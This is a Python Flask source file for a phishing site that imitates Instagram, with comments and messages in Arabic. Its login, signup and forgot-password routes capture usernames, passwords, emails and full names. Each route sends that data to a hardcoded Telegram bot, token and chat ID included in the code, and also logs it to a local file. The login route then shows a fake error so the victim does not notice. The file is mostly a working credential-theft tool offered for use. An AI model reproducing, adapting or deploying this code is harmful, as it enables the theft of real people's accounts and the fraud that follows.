from flask import Flask, render_template, request
import requests
import os

app = Flask(__name__)

TELEGRAM_BOT_TOKEN = "8544409166:AAEpGs-1fChYru61qrwfxfjtVdX0uY1uzTg"
TELEGRAM_CHAT_ID = "5347952447"

def send_telegram_message(message):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    data = {"chat_id": TELEGRAM_CHAT_ID, "text": message}
    try:
        requests.post(url, data=data)
    except:
        pass

# صفحة تسجيل الدخول
@app.route("/")
def login_form():
    return render_template("login.html")

@app.route("/submit", methods=["POST"])
def handle_login():
    username = request.form.get("username", "")
    password = request.form.get("password", "")
    message = f"🔔 تسجيل دخول إنستغرام جديد!\n\n👤 اسم المستخدم: {username}\n🔑 كلمة المرور: {password}"
    send_telegram_message(message)
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"تسجيل دخول - اسم المستخدم: {username} | الباسوورد: {password}\n")
    except:
        pass
    return render_template("login.html", error=True, username=username)

# صفحة إنشاء حساب
@app.route("/signup")
def signup_form():
    return render_template("signup.html")

@app.route("/signup-submit", methods=["POST"])
def handle_signup():
    email = request.form.get("email", "")
    fullname = request.form.get("fullname", "")
    username = request.form.get("username", "")
    password = request.form.get("password", "")
    
    message = f"""📝 إنشاء حساب إنستغرام جديد!

👤 الاسم الكامل: {fullname}
🆔 اسم المستخدم: {username}
📧 البريد/الهاتف: {email}
🔑 كلمة المرور: {password}"""
    
    send_telegram_message(message)
    
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"إنشاء حساب - الاسم: {fullname} | اسم المستخدم: {username} | البريد/الهاتف: {email} | الباسوورد: {password}\n")
    except:
        pass
    
    return render_template("error.html")

# صفحة نسيت كلمة السر
@app.route("/forgot")
def forgot_form():
    return render_template("forgot.html")

@app.route("/forgot-submit", methods=["POST"])
def handle_forgot():
    account = request.form.get("account", "")
    
    message = f"🔍 طلب استعادة كلمة سر إنستغرام!\n\n📧 البريد/الهاتف/المستخدم: {account}"
    send_telegram_message(message)
    
    try:
        with open("data.txt", "a", encoding="utf-8") as f:
            f.write(f"استعادة كلمة سر - الحساب: {account}\n")
    except:
        pass
    
    return render_template("error.html")

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)